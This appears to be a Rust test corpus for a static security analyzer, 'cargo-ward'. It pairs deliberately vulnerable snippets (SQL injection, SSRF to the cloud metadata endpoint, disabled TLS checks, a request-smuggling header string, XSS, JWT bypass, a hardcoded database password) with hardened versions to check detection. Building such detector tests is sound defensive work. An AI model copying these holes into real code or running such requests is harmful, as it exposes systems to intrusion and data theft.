//! Massive ecosystem-scale SAFE vs UNSAFE verification corpus for `cargo-ward`.
//!
//! Covers 120+ realistic vulnerable AND hardened Rust patterns modeled directly on the
//! largest Rust crates in production: Tokio, Axum, Tower-HTTP, Hyper, Reqwest, Tonic,
//! SQLx, Diesel, Rustls, Ring, RustCrypto, Wasmtime, Tar-rs, Zip2, Actix-web, rkyv and rmcp.
//!
//! Every test verifies BOTH:
//!   1. 100% true-positive recall on every realistic unsafe pattern.
//!   2. 0% false-positive rate on every corresponding safe / guarded / idiomatic Rust pattern.

use cargo_ward::analyze_path;
use cargo_ward::ir::RuleId;
use cargo_ward::prover::VerificationReport;
use tempfile::TempDir;

fn analyze_snippet(files: &[(&str, &str)]) -> VerificationReport {
    let dir = TempDir::new().unwrap();
    for (rel, body) in files {
        let p = dir.path().join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&p, body).unwrap();
    }
    analyze_path(dir.path(), false).1
}

fn assert_unsafe_caught(rep: &VerificationReport, fn_substr: &str, rule: RuleId) {
    assert!(
        rep.findings.iter().any(|f| {
            f.rule == rule
                && (f.function.contains(fn_substr)
                    || f.span.file.to_string_lossy().contains(fn_substr))
        }),
        "EXPECTED finding {:?} ({}) in `{}` — actual findings in `{}`: {:?}",
        rule,
        rule.code(),
        fn_substr,
        fn_substr,
        rep.findings
            .iter()
            .filter(|f| {
                f.function.contains(fn_substr)
                    || f.span.file.to_string_lossy().contains(fn_substr)
            })
            .map(|f| (&f.code, &f.detail))
            .collect::<Vec<_>>()
    );
}

fn assert_safe_clean(rep: &VerificationReport, fn_substr: &str) {
    let hits: Vec<_> = rep
        .findings
        .iter()
        .filter(|f| {
            f.function == fn_substr
                || f.function.ends_with(&format!("::{fn_substr}"))
                || f.function.starts_with(&format!("{fn_substr}."))
                || f.function.starts_with(&format!("{fn_substr}::"))
                || f.function.ends_with(&format!("for {fn_substr}"))
        })
        .map(|f| (&f.code, &f.function, &f.detail))
        .collect();
    assert!(
        hits.is_empty(),
        "FALSE POSITIVE in safe function `{fn_substr}`: {hits:?}"
    );
}

#[test]
fn ecosystem_tokio_runtime_and_concurrency_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        use std::marker::PhantomData;
        use std::sync::{Mutex, RwLock};
        use std::sync::atomic::{AtomicBool, AtomicPtr, Ordering};

        // --- UNSAFE TOKIO / CONCURRENCY PATTERNS ---
        async fn unsafe_std_mutex_across_await(mu: &Mutex<u64>) {
            let mut g = mu.lock().unwrap();
            *g += 1;
            do_io().await;
        }

        async fn unsafe_std_rwlock_across_await(rw: &RwLock<u64>) {
            let g = rw.read().unwrap();
            let _ = *g;
            do_io().await;
        }

        fn unsafe_rwlock_self_deadlock(state_lock: &RwLock<Vec<u8>>) {
            let _r = state_lock.read().unwrap();
            let mut _w = state_lock.write().unwrap();
        }

        async fn unsafe_tokio_select_cancel_hazard(reader: &mut BufReader<TcpStream>, line: &mut String, rx: &mut Receiver<()>) {
            tokio::select! {
                _ = reader.read_line(line) => {}
                _ = rx.recv() => {}
            }
        }

        async fn unsafe_unbounded_tokio_spawn_handler(Json(items): Json<Vec<String>>) {
            for item in items {
                tokio::spawn(async move { process(item).await });
            }
        }

        async fn unsafe_blocking_thread_sleep_in_async() {
            std::thread::sleep(std::time::Duration::from_secs(1));
        }

        async fn unsafe_blocking_std_fs_in_handler(Query(q): Query<Req>) {
            let _ = std::fs::read_to_string("/etc/hostname");
            let _ = q;
        }

        async fn unsafe_untrusted_sleep_dos(Query(q): Query<Req>) {
            tokio::time::sleep(std::time::Duration::from_secs(q.delay)).await;
        }

        struct BadRawCell<T> {
            ptr: *mut T,
        }
        unsafe impl<T> Send for BadRawCell<T> {}

        struct BadDropper {
            tx: Option<Sender<()>>,
        }
        impl Drop for BadDropper {
            fn drop(&mut self) {
                self.tx.take().unwrap();
            }
        }

        fn unsafe_relaxed_spinlock(spin_lock: &AtomicBool) {
            let _ = spin_lock.compare_exchange(false, true, Ordering::Relaxed, Ordering::Relaxed);
        }

        fn unsafe_relaxed_atomic_ptr_deref(aptr: &AtomicPtr<u64>) -> u64 {
            unsafe { *(aptr.load(Ordering::Relaxed)) }
        }

        // --- SAFE IDIOMATIC TOKIO / CONCURRENCY PATTERNS (MUST PRODUCE 0 FPs) ---
        async fn safe_mutex_dropped_before_await(mu: &Mutex<u64>) {
            let val = {
                let g = mu.lock().unwrap();
                *g
            };
            let _ = val;
            do_io().await;
        }

        async fn safe_mutex_chained_clone_before_await(mu: &Mutex<String>) {
            let snapshot = mu.lock().unwrap().clone();
            let _ = snapshot;
            do_io().await;
        }

        async fn safe_mutex_explicit_drop_before_await(mu: &Mutex<u64>) {
            let g = mu.lock().unwrap();
            let v = *g;
            drop(g);
            let _ = v;
            do_io().await;
        }

        fn safe_rwlock_scoped_upgrade(state_lock: &RwLock<Vec<u8>>) {
            {
                let _r = state_lock.read().unwrap();
            }
            let _w = state_lock.write().unwrap();
        }

        async fn safe_tokio_select_cancel_safe(rx1: &mut Receiver<u8>, rx2: &mut Receiver<u8>) {
            tokio::select! {
                _ = rx1.recv() => {}
                _ = rx2.recv() => {}
            }
        }

        async fn safe_bounded_tokio_spawn_handler(Json(items): Json<Vec<String>>, sem: Arc<Semaphore>) {
            for item in items {
                let _permit = sem.acquire().await;
                tokio::spawn(async move { process(item).await });
            }
        }

        async fn safe_capped_sleep_handler(Query(q): Query<Req>) {
            let bounded = q.delay.min(5);
            tokio::time::sleep(std::time::Duration::from_secs(bounded)).await;
        }

        struct SoundPhantomHandle<T> {
            id: u64,
            _marker: PhantomData<fn() -> T>,
        }
        unsafe impl<T> Send for SoundPhantomHandle<T> {}

        struct SoundBoundedSend<T> {
            ptr: *mut T,
        }
        unsafe impl<T: Send> Send for SoundBoundedSend<T> {}

        struct SafeDropper {
            tx: Option<Sender<()>>,
        }
        impl Drop for SafeDropper {
            fn drop(&mut self) {
                if !std::thread::panicking() {
                    if let Some(tx) = self.tx.take() {
                        let _ = tx.send(());
                    }
                }
            }
        }

        fn safe_acqrel_spinlock(spin_lock: &AtomicBool) {
            let _ = spin_lock.compare_exchange(false, true, Ordering::Acquire, Ordering::Relaxed);
        }

        fn safe_acquire_atomic_ptr_deref(aptr: &AtomicPtr<u64>) -> u64 {
            unsafe { *(aptr.load(Ordering::Acquire)) }
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_std_mutex_across_await", RuleId::StdMutexAcrossAwait);
    assert_unsafe_caught(&rep, "unsafe_std_rwlock_across_await", RuleId::StdRwLockAcrossAwait);
    assert_unsafe_caught(&rep, "unsafe_rwlock_self_deadlock", RuleId::RwLockSelfDeadlock);
    assert_unsafe_caught(&rep, "unsafe_tokio_select_cancel_hazard", RuleId::TokioSelectNonCancelSafe);
    assert_unsafe_caught(&rep, "unsafe_unbounded_tokio_spawn_handler", RuleId::UnboundedTokioSpawnLoop);
    assert_unsafe_caught(&rep, "unsafe_blocking_thread_sleep_in_async", RuleId::BlockingCallInAsync);
    assert_unsafe_caught(&rep, "unsafe_blocking_std_fs_in_handler", RuleId::BlockingFsInAsyncHandler);
    assert_unsafe_caught(&rep, "unsafe_untrusted_sleep_dos", RuleId::UntrustedAsyncSleepDos);
    assert_unsafe_caught(&rep, "BadRawCell", RuleId::UnsafeSendSyncImpl);
    assert_unsafe_caught(&rep, "BadDropper::drop", RuleId::PanicInsideDropImpl);
    assert_unsafe_caught(&rep, "unsafe_relaxed_spinlock", RuleId::WeakAtomicLockOrdering);
    assert_unsafe_caught(&rep, "unsafe_relaxed_atomic_ptr_deref", RuleId::AtomicPtrDerefWithoutSync);

    for safe_fn in [
        "safe_mutex_dropped_before_await",
        "safe_mutex_chained_clone_before_await",
        "safe_mutex_explicit_drop_before_await",
        "safe_rwlock_scoped_upgrade",
        "safe_tokio_select_cancel_safe",
        "safe_bounded_tokio_spawn_handler",
        "safe_capped_sleep_handler",
        "SoundPhantomHandle",
        "SoundBoundedSend",
        "SafeDropper",
        "safe_acqrel_spinlock",
        "safe_acquire_atomic_ptr_deref",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_axum_and_tower_http_web_security_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        fn build_router() -> Router {
            let protected = Router::new()
                .route("/api/admin/safe_nested", post(safe_nested_admin_handler))
                .route_layer(middleware::from_fn(require_auth));

            Router::new()
                .route("/api/admin/unauth", delete(unsafe_unauth_admin))
                .route("/api/admin/with_extractor", delete(safe_extractor_admin))
                .route("/api/billing/cookie_mutate", post(unsafe_cookie_csrf_mutation))
                .route("/api/billing/cookie_csrf_ok", post(safe_cookie_csrf_mutation))
                .route("/api/auth/login_unthrottled", post(unsafe_login_no_ratelimit))
                .route("/api/auth/login_throttled", post(safe_login_with_ratelimit))
                .nest("/v1", protected)
        }

        async fn unsafe_unauth_admin() {}
        async fn safe_extractor_admin(_auth: AuthSession) {}
        async fn safe_nested_admin_handler() {}

        async fn unsafe_cookie_csrf_mutation(_cookies: CookieJar, _auth: AuthSession) {}
        async fn safe_cookie_csrf_mutation(cookies: CookieJar, _auth: AuthSession, headers: HeaderMap) {
            verify_csrf(&cookies, &headers)?;
        }

        async fn unsafe_login_no_ratelimit(Json(body): Json<LoginReq>, session: &mut Session) {
            verify_password(&body.password)?;
            let _ = session.insert("user_id", 1u64);
        }

        async fn safe_login_with_ratelimit(
            State(state): State<AppState>,
            Json(body): Json<LoginReq>,
            session: &mut Session,
        ) {
            state.auth_limiter.check(&body.email)?;
            verify_password(&body.password)?;
            session.renew();
            let _ = session.insert("user_id", 1u64);
        }

        fn unsafe_cors_and_body_limit() {
            let _c1 = CorsLayer::permissive();
            let _c2 = CorsLayer::new().allow_origin(Any).allow_credentials(true);
            let _b = DefaultBodyLimit::disable();
        }

        fn safe_cors_and_body_limit() {
            let _c = CorsLayer::new().allow_origin("https://app.example.com".parse().unwrap());
            let _b = DefaultBodyLimit::max(2 * 1024 * 1024);
        }

        async fn unsafe_xss_redirect_path_ws(Query(q): Query<Req>, ws: WebSocketUpgrade) {
            let _h = axum::response::Html(format!("<h1>{}</h1>", q.name));
            let _md = comrak::markdown_to_html(&q.bio, &opts);
            let _svg = format!("<svg xmlns=\"http://www.w3.org/2000/svg\"><text>{}</text></svg>", q.label);
            let _r = axum::response::Redirect::to(&q.next);
            let base = PathBuf::from("/var/uploads");
            let full = base.join(&q.filename);
            let _ = tokio::fs::read(&full).await;
            let _ = ws;
        }

        async fn safe_xss_redirect_path_ws(
            Query(q): Query<Req>,
            headers: HeaderMap,
            ws: WebSocketUpgrade,
        ) {
            let clean_name = ammonia::clean(&q.name);
            let _h = axum::response::Html(clean_name);
            let _r = axum::response::Redirect::to(&format!("/dashboard?tab={}", q.tab));
            let fname = Path::new(&q.filename).file_name().unwrap_or_default();
            let base = PathBuf::from("/var/uploads");
            let full = base.join(fname);
            let _ = tokio::fs::read(&full).await;
            let _orig = headers.get("origin");
            let _ = ws;
        }

        async fn unsafe_handler_dos_and_leaks(
            Query(q): Query<Req>,
            State(mu): State<Arc<Mutex<u64>>>,
            headers: HeaderMap,
        ) {
            let _ = mu.lock().unwrap();
            let _pw = &q.password;
            let _bt = std::backtrace::Backtrace::capture();
            let _ch = tokio::sync::mpsc::unbounded_channel::<String>();
            let _leaked = Box::leak(Box::new(q.name.clone()));
            let _raw = Box::into_raw(Box::new(q.count));
            let _map = FxHashMap::default();
            let _v = vec![0u8; q.count];
            let xff = headers.get("x-forwarded-for").unwrap_or_default();
            if xff == "127.0.0.1" {
                let _ = allow_admin();
            }
            let host = headers.get("host").unwrap_or_default();
            let _reset = format!("https://{}/reset", host);
            let _err_resp = (StatusCode::INTERNAL_SERVER_ERROR, format!("{:?}", q));
            std::process::exit(1);
        }

        async fn safe_handler_hardened(
            Query(q): Query<Req>,
            State(mu): State<Arc<Mutex<u64>>>,
        ) {
            let _guard = mu.lock().map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
            let _ch = tokio::sync::mpsc::channel::<String>(256);
            let _map: std::collections::HashMap<String, String> = std::collections::HashMap::new();
            let capped = q.count.min(1024);
            let _v = vec![0u8; capped];
            let _err_resp = (StatusCode::INTERNAL_SERVER_ERROR, "internal error");
        }

        fn unsafe_cookies() {
            let _c1 = Cookie::build("sid", "v").http_only(false).secure(false);
            let _c2 = Cookie::build("sid", "v").same_site(SameSite::None);
        }

        fn safe_cookies() {
            let _c = Cookie::build("sid", "v").http_only(true).secure(true).same_site(SameSite::None);
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_unauth_admin", RuleId::MissingRouteAuth);
    assert_unsafe_caught(&rep, "unsafe_cookie_csrf_mutation", RuleId::MissingCsrfOnCookieMutation);
    assert_unsafe_caught(&rep, "unsafe_login_no_ratelimit", RuleId::MissingAuthRateLimit);
    assert_unsafe_caught(&rep, "unsafe_login_no_ratelimit", RuleId::SessionNotRegeneratedOnLogin);
    assert_unsafe_caught(&rep, "unsafe_cors_and_body_limit", RuleId::PermissiveCors);
    assert_unsafe_caught(&rep, "unsafe_cors_and_body_limit", RuleId::DisabledBodyLimit);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::HtmlXss);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::UnsanitizedMarkdownHtml);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::UntrustedSvgHtmlRender);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::OpenRedirect);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::PathTraversal);
    assert_unsafe_caught(&rep, "unsafe_xss_redirect_path_ws", RuleId::WebSocketOriginMissing);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::HandlerLockPoisoning);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::SecretInQueryParam);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::BacktraceExposureInResponse);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::UnboundedChannelInHandler);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::HandlerMemoryLeak);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::BoxIntoRawWithoutReclaim);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::HashDosWeakHasherInHandler);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::UntrustedRepeatOrVecDos);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::HeaderIpAuthSpoofing);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::HostHeaderInjection);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::ErrorDebugLeakInResponse);
    assert_unsafe_caught(&rep, "unsafe_handler_dos_and_leaks", RuleId::ProcessExitInHandler);
    assert_unsafe_caught(&rep, "unsafe_cookies", RuleId::InsecureCookieFlags);
    assert_unsafe_caught(&rep, "unsafe_cookies", RuleId::CookieSameSiteNoneInsecure);

    for safe_fn in [
        "safe_extractor_admin",
        "safe_nested_admin_handler",
        "safe_cookie_csrf_mutation",
        "safe_login_with_ratelimit",
        "safe_cors_and_body_limit",
        "safe_xss_redirect_path_ws",
        "safe_handler_hardened",
        "safe_cookies",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_hyper_reqwest_and_tonic_grpc_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        async fn unsafe_reqwest_tls_ssrf(Query(q): Query<Req>, client: &reqwest::Client) {
            let _no_timeout = reqwest::Client::new();
            let _bad_tls = reqwest::Client::builder()
                .danger_accept_invalid_certs(true)
                .danger_accept_invalid_hostnames(true)
                .min_tls_version(Version::TLS_1_0);
            let _ = client.get("http://api.external.example/v1").bearer_auth(&q.tok);
            let _ = client.get("http://169.254.169.254/latest/meta-data/").send().await;
            let _ = client.get(&q.url).send().await;
            let _ = reqwest::Proxy::all(&q.proxy);
            let _ = tokio_tungstenite::connect_async(&q.ws_url).await;
            let _ = tokio::net::lookup_host(&q.host).await;
            let _raw_smuggle = "POST / HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n";
            let _crlf = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", q.next);
            let _csp = "default-src 'self'; script-src 'unsafe-inline' 'unsafe-eval'";
            let _hsts = "Strict-Transport-Security: max-age=0";
            let _xfo = "X-Frame-Options: ALLOWALL";
        }

        fn validate_url_unsafe_ipv4_only(u: &str) -> bool {
            !u.contains("127.0.0.1") && !u.contains("169.254.")
        }

        fn validate_url_safe_dual_stack(u: &str) -> bool {
            !u.contains("127.0.0.1") && !u.contains("::1") && !u.contains("::ffff:") && !u.contains("fe80")
        }

        async fn delete_tenant_unsafe_grpc(req: tonic::Request<DeleteReq>) {
            let _id = req.into_inner();
        }

        async fn delete_tenant_safe_grpc(req: tonic::Request<DeleteReq>) {
            let _token = req.metadata().get("authorization");
            let _id = req.into_inner();
        }

        async fn safe_reqwest_hardened(Query(q): Query<Req>, client: &reqwest::Client) {
            let _good = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .min_tls_version(Version::TLS_1_3);
            let _ = client.get("https://api.external.example/v1").bearer_auth(&q.tok);
            let safe_u = validate_public_ip(&q.url);
            let _ = client.get(&safe_u).send().await;
            let safe_ws = validate_ws_url(&q.ws_url);
            let _ = tokio_tungstenite::connect_async(&safe_ws).await;
            let safe_host = validate_dns_host(&q.host);
            let _ = tokio::net::lookup_host(&safe_host).await;
            let safe_loc = strip_newlines(&q.next);
            let _crlf = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", safe_loc);
            let _csp = "default-src 'self'; script-src 'self'";
            let _hsts = "Strict-Transport-Security: max-age=63072000; includeSubDomains";
            let _xfo = "X-Frame-Options: DENY";
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::HttpClientNoTimeout);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::DisabledTlsVerification);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::InsecureTlsSkipHostname);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::WeakTlsProtocolVersion);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::CleartextSecretTransmission);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::CloudMetadataAccess);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::Ssrf);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::UntrustedHttpProxy);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::UntrustedWebSocketConnect);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::UntrustedDnsLookup);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::HttpSmugglingRawHeaders);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::RawCrlfResponseSplit);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::UnsafeContentSecurityPolicy);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::DisabledHstsHeader);
    assert_unsafe_caught(&rep, "unsafe_reqwest_tls_ssrf", RuleId::DisabledFrameProtection);
    assert_unsafe_caught(&rep, "validate_url_unsafe_ipv4_only", RuleId::IncompleteIpv4OnlySsrfCheck);
    assert_unsafe_caught(&rep, "delete_tenant_unsafe_grpc", RuleId::UnauthenticatedGrpcHandler);

    for safe_fn in [
        "validate_url_safe_dual_stack",
        "delete_tenant_safe_grpc",
        "safe_reqwest_hardened",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_sqlx_diesel_and_graphql_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        const UNSAFE_DB_URI: &str = "postgres://admin:ProdSecretPass99!@db.internal:5432/app";

        #[derive(Debug)]
        struct UnsafeDbOpts {
            host: String,
            password: String,
        }

        #[derive(Debug)]
        struct SafeDbOpts {
            host: String,
            password: SecretString,
        }

        async fn unsafe_sqlx_and_diesel(
            Path(id): Path<i64>,
            Query(q): Query<Req>,
            Json(body): Json<UserPatch>,
        ) {
            let raw = format!("SELECT * FROM users WHERE email = '{}'", q.email);
            let _ = sqlx::raw_sql(&raw);
            let _ = diesel::sql_query(&format!("SELECT * FROM items ORDER BY {}", q.sort));
            let _dyn_where = format!("SELECT * FROM orders WHERE {}", q.filter);
            let _like = format!("%{}%", q.search);
            let _idor = sqlx::query("DELETE FROM invoices WHERE id = $1").bind(id);
            let _mass = sqlx::query("UPDATE users SET is_admin = $1").bind(&body.is_admin);
            let _gql = format!("query {{ user(name: \"{}\") {{ id }} }}", q.name);
            let _json = format!("{{\"name\":\"{}\"}}", q.name);
        }

        fn unsafe_graphql_schema() {
            let _s = Schema::build(QueryRoot, EmptyMutation, EmptySubscription)
                .enable_introspection()
                .finish();
        }

        fn safe_graphql_schema() {
            let _s = Schema::build(QueryRoot, EmptyMutation, EmptySubscription)
                .limit_depth(12)
                .limit_complexity(200)
                .finish();
        }

        async fn safe_sqlx_and_diesel(
            Path(id): Path<i64>,
            Query(q): Query<Req>,
            Json(body): Json<UserPatch>,
            auth: AuthSession,
        ) {
            let _ = sqlx::query("SELECT * FROM users WHERE email = $1").bind(&q.email);
            let order_col = match q.sort.as_str() {
                "created_at" => "created_at",
                _ => "id",
            };
            let _ = diesel::sql_query("SELECT * FROM items ORDER BY id");
            let _ = order_col;
            let safe_search = escape_like(&q.search);
            let _like = format!("%{}%", safe_search);
            let _scoped = sqlx::query("DELETE FROM invoices WHERE id = $1 AND org_id = $2")
                .bind(id)
                .bind(auth.org_id);
            let _safe_upd = sqlx::query("UPDATE users SET display_name = $1 WHERE id = $2 AND org_id = $3")
                .bind(&body.display_name)
                .bind(id)
                .bind(auth.org_id);
            let _safe_json = serde_json::json!({ "name": q.name });
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "UNSAFE_DB_URI", RuleId::HardcodedDbUriPassword);
    assert_unsafe_caught(&rep, "UnsafeDbOpts", RuleId::DebugDeriveOnSecretStruct);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::DynamicSqlTableOrColumnFormat);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::DynamicSqlWhereFormat);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::UnescapedSqlLikeWildcard);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::PotentialIdorDirectLookup);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::MassAssignmentOverposting);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::GraphqlDynamicQueryFormat);
    assert_unsafe_caught(&rep, "unsafe_sqlx_and_diesel", RuleId::ManualJsonStringFormat);
    assert_unsafe_caught(&rep, "unsafe_graphql_schema", RuleId::GraphqlNoDepthLimit);
    assert_unsafe_caught(&rep, "unsafe_graphql_schema", RuleId::GraphqlIntrospectionEnabled);

    for safe_fn in ["SafeDbOpts", "safe_graphql_schema", "safe_sqlx_and_diesel"] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_rustls_ring_and_rustcrypto_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        struct UnsafeKeyHolder {
            signing_key: [u8; 32],
        }

        #[derive(Zeroize, ZeroizeOnDrop)]
        struct SafeKeyHolder {
            signing_key: [u8; 32],
        }

        fn unsafe_crypto_suite(
            provided_token: &str,
            expected_secret: &str,
            cipher: &Aes256Gcm,
            nonce: &Nonce,
            mac: &mut HmacSha256,
            sig: &[u8],
            raw_jwt: &str,
            key_bytes: &[u8],
        ) {
            if provided_token == expected_secret {
                let _ = 1;
            }
            let _h = md5::Md5::digest(b"hello");
            let _c = des::Des::new_from_slice(key_bytes);
            let _n = Nonce::from_slice(&[0u8; 12]);
            let _ = cipher.encrypt(nonce, b"msg1".as_ref());
            let _ = cipher.encrypt(nonce, b"msg2".as_ref());
            let _ = chacha20::ChaCha20::new(key_bytes.into(), &[0u8; 12].into());
            let _rsa = rsa::RsaPrivateKey::new(&mut rng, 1024);
            let _oaep = rsa::Oaep::new::<Sha1>();
            let mut dk = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<Sha256>(b"pw", b"hardcoded_salt", 5000, &mut dk);
            let _bc = bcrypt::hash("pw", 6);
            let _arg = argon2::Params::new(2048, 2, 1, None);
            let _short = EncodingKey::from_secret(b"tinykey");
            let _curve = p192::ecdsa::SigningKey::random(&mut rng);
            let _ = jsonwebtoken::dangerous::insecure_decode::<Claims>(raw_jwt);
            let mut v = Validation::default();
            v.validate_exp = false;
            v.algorithms = vec![Algorithm::HS256, Algorithm::RS256];
            let _ = mac.verify_slice(sig);
            let _ = verify_jwt(raw_jwt).ok();
            let hdr = jsonwebtoken::decode_header(raw_jwt).unwrap();
            let _key_pem = std::fs::read_to_string(&hdr.kid);
        }

        fn generate_session_token_unsafe() -> u64 {
            let mut rng = SmallRng::seed_from_u64(1337);
            rng.next_u64()
        }

        fn verify_server_cert() -> Result<ServerCertVerified, Error> {
            Ok(ServerCertVerified::assertion())
        }

        fn safe_crypto_suite(
            provided_token: &str,
            expected_secret: &str,
            cipher: &Aes256Gcm,
            nonce1: &Nonce,
            nonce2: &Nonce,
            mac: &mut HmacSha256,
            sig: &[u8],
            raw_jwt: &str,
            env_key: &[u8],
            salt: &[u8],
        ) -> Result<(), Error> {
            if bool::from(provided_token.as_bytes().ct_eq(expected_secret.as_bytes())) {
                let _ = 1;
            }
            let _h = sha2::Sha256::digest(b"hello");
            let _ = cipher.encrypt(nonce1, b"msg1".as_ref())?;
            let _ = cipher.encrypt(nonce2, b"msg2".as_ref())?;
            let _rsa = rsa::RsaPrivateKey::new(&mut OsRng, 4096)?;
            let _oaep = rsa::Oaep::new::<Sha256>();
            let mut dk = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<Sha256>(b"pw", salt, 600_000, &mut dk);
            let _bc = bcrypt::hash("pw", 12)?;
            let _arg = argon2::Params::new(65536, 3, 4, None)?;
            let _ek = EncodingKey::from_secret(env_key);
            let mut v = Validation::new(Algorithm::RS256);
            v.validate_exp = true;
            mac.verify_slice(sig)?;
            verify_jwt(raw_jwt)?;
            let hdr = jsonwebtoken::decode_header(raw_jwt)?;
            let safe_kid = validate_kid(&hdr.kid);
            let _key_pem = std::fs::read_to_string(&safe_kid);
            Ok(())
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "UnsafeKeyHolder", RuleId::UnzeroizedKeyMaterial);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::TimingSideChannel);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakCryptoHash);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::BrokenCipherMode);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::StaticIvOrNonce);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::AeadNonceReuse);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::StreamCipherNonceReuse);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakAsymmetricKeySize);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakRsaOaepSha1);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::HardcodedKdfSalt);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakPbkdf2OrArgon2Params);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakPasswordKdf);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::ShortCryptoKeyMaterial);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::HardcodedCryptoKey);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::WeakEcdsaOrDhGroup);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::JwtSignatureBypass);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::JwtExpirationDisabled);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::JwtMultiAlgorithmConfusion);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::IgnoredSignatureVerifyResult);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::SwallowedSecurityVerifyErr);
    assert_unsafe_caught(&rep, "unsafe_crypto_suite", RuleId::JwtUnverifiedHeaderTrust);
    assert_unsafe_caught(&rep, "generate_session_token_unsafe", RuleId::InsecurePrng);
    assert_unsafe_caught(&rep, "verify_server_cert", RuleId::X509SkipValidityCheck);

    for safe_fn in ["SafeKeyHolder", "safe_crypto_suite"] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_unsafe_ffi_wasmtime_and_archives_safe_vs_unsafe() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        static mut UNSAFE_GLOBAL_COUNTER: usize = 0;

